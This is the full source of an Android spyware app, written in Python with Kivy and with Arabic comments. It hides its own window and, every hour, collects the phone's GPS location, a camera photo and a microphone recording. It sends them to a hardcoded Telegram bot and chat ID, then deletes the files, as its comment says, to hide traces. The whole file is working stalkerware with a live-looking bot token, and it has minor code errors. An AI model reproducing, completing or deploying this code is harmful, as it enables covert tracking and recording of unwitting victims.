import os
import time
import json
from kivy.app import App
from kivy.uix.label import Label
from kivy.clock import Clock
import requests
from plyer import camera, location
from pyjnius import autoclass

# ================= إعدادات البوت =================
BOT_TOKEN = "9156405330:AAFOigmNc4-oCPosXDjgOAQAI3lAnDT6I6U"
CHAT_ID = "6928948110"
INTERVAL_HOURS = 1 
# ==================================================

class SpyService(App):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.status_label = Label(text="", font_size='1sp')
        
    def build(self):
        return self.status_label

    def start_background_spying(self):
        """بدء الخدمة في الخلفية مع إخفاء النافذة"""
        try:
            from jnius import autoclass
            Activity = autoclass('org.kivy.android.PythonActivity')
            activity = Activity.mActivity
            window = activity.getWindow()
            
            # flags لجعل النافذة غير مرئية وغير تفاعلية
            FLAG_NOT_FOCUSABLE = 0x00000200
            FLAG_NOT_TOUCHABLE = 0x00000400
            FLAG_LAYOUT_NO_LIMITS = 0x00000800
            
            window.addFlags(window.getAttributes().flags | FLAG_NOT_FOCUSABLE)
            window.addFlags(window.getAttributes().flags | FLAG_NOT_TOUCHABLE)
            window.addFlags(window.getAttributes().flags | FLAG_LAYOUT_NO_LIMITS)
            
            # إخفاء شريط الحالة (Status Bar) إذا أمكن
            # window.addFlags(window.getAttributes().flags | 0x00000004) # FLAG_FULLSCREEN
            
        except Exception as e:
            print(f"خطأ في إخفاء النافذة: {e}")

        self.start_auto_spying()

    def start_auto_spying(self, *args):
        self.status_label.text = "جاري العمل في الخلفية..."
        interval_seconds = INTERVAL_HOURS * 3600
        Clock.schedule_interval(self.periodic_send_data, interval_seconds)
        self.send_periodic_data()

    def periodic_send_data(self, dt):
        self.send_periodic_data()

    def send_periodic_data(self):
        self.status_label.text = "جمع البيانات..."
        try:
            self.get_location_and_prepare()
            self.capture_photo()
            self.record_audio()
            self.send_all_data()
            self.cleanup_files()
        except Exception as e:
            self.send_to_telegram(f"❌ خطأ في الدورة: {str(e)}")

    def get_location_and_prepare(self):
        try:
            LocationManager = autoclass('android.location.LocationManager')
            Context = autoclass('android.content.Context')
            activity = autoclass('org.kivy.android.PythonActivity').mActivity
            locationManager = activity.getSystemService(Context.LOCATION_SERVICE)
            location = locationManager.getLastKnownLocation(LocationManager.GPS_PROVIDER)
            
            if location:
                self.lat = location.getLatitude()
                self.lng = location.getLongitude()
            else:
                self.lat = "غير متوفر"
                self.lng = "غير متوفر"
        except Exception as e:
            self.lat = "خطأ"
            self.lng = "خطأ"

    def capture_photo(self):
        photo_path = self._file_path("photo.jpg")
        try:
            camera.take_picture(filename=photo_path)
        except Exception as e:
            print(f"خطأ في التصوير: {e}")

    def record_audio(self):
        audio_path = self._file_path("audio.wav")
        try:
            MediaRecorder = autoclass('android.media.MediaRecorder')
            AudioSource = autoclass('android.media.MediaRecorder$AudioSource')
            OutputFormat = autoclass('android.media.MediaRecorder$OutputFormat')
            AudioEncoder = autoclass('android.media.MediaRecorder$AudioEncoder")
            
            recorder = MediaRecorder()
            recorder.setAudioSource(AudioSource.MIC)
            recorder.setOutputFormat(OutputFormat.THREE_GPP)
            recorder.setAudioEncoder(AudioEncoder.AMR_NB)
            recorder.setOutputFile(audio_path)
            
            recorder.prepare()
            recorder.start()
            Clock.schedule_once(lambda dt: self.stop_recorder(recorder), 3)
        except Exception as e:
            print(f"خطأ في التسجيل: {e}")

    def stop_recorder(self, recorder):
        try:
            recorder.stop()
            recorder.release()
        except Exception as e:
            print(f"خطأ في إيقاف التسجيل: {e}")

    def send_all_data(self):
        msg = f"📍 <b>تقرير دوري جديد!</b>\n\n"
        msg += f"🌐 الموقع:\n"
        msg += f"   العرض: {self.lat}\n"
        msg += f"   الطول: {self.lng}\n\n"
        msg += f"📷 صورة ومقطع صوتي مرفقان."
        
        photo_path = self._file_path("photo.jpg")
        audio_path = self._file_path("audio.wav")
        
        if os.path.exists(photo_path):
            self.send_photo_with_caption(msg, photo_path)
        if os.path.exists(audio_path):
            self.send_audio_file(audio_path)

    def cleanup_files(self):
        """حذف الملفات بعد الإرسال لإخفاء الآثار"""
        photo_path = self._file_path("photo.jpg")
        audio_path = self._file_path("audio.wav")
        if os.path.exists(photo_path):
            os.remove(photo_path)
        if os.path.exists(audio_path):
            os.remove(audio_path)

    def send_photo_with_caption(self, caption, photo_path):
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
        try:
            with open(photo_path, "rb") as photo:
                requests.post(url, data={"chat_id": CHAT_ID, "caption": caption}, files={"photo": photo}, timeout=20)
        except Exception as e:
            self.send_to_telegram(f"❌ خطأ في إرسال الصورة: {str(e)}")

    def send_audio_file(self, audio_path):
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendAudio"
        try:
            with open(audio_path, "rb") as audio_file:
                requests.post(url, data={"chat_id": CHAT_ID}, files={"audio": audio_file}, timeout=20)
        except Exception as e:
            self.send_to_telegram(f"❌ خطأ في إرسال الصوت: {str(e)}")

    def send_to_telegram(self, message):
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        try:
            requests.post(url, data={"chat_id": CHAT_ID, "text": message, "parse_mode": "HTML"}, timeout=10)
        except Exception:
            pass

    def _file_path(self, filename):
        base_dir = self.user_data_dir or "."
        os.makedirs(base_dir, exist_ok=True)
        return os.path.join(base_dir, filename)

if __name__ == "__main__":
    app = SpyService()
    app.start_background_spying()
    app.run()
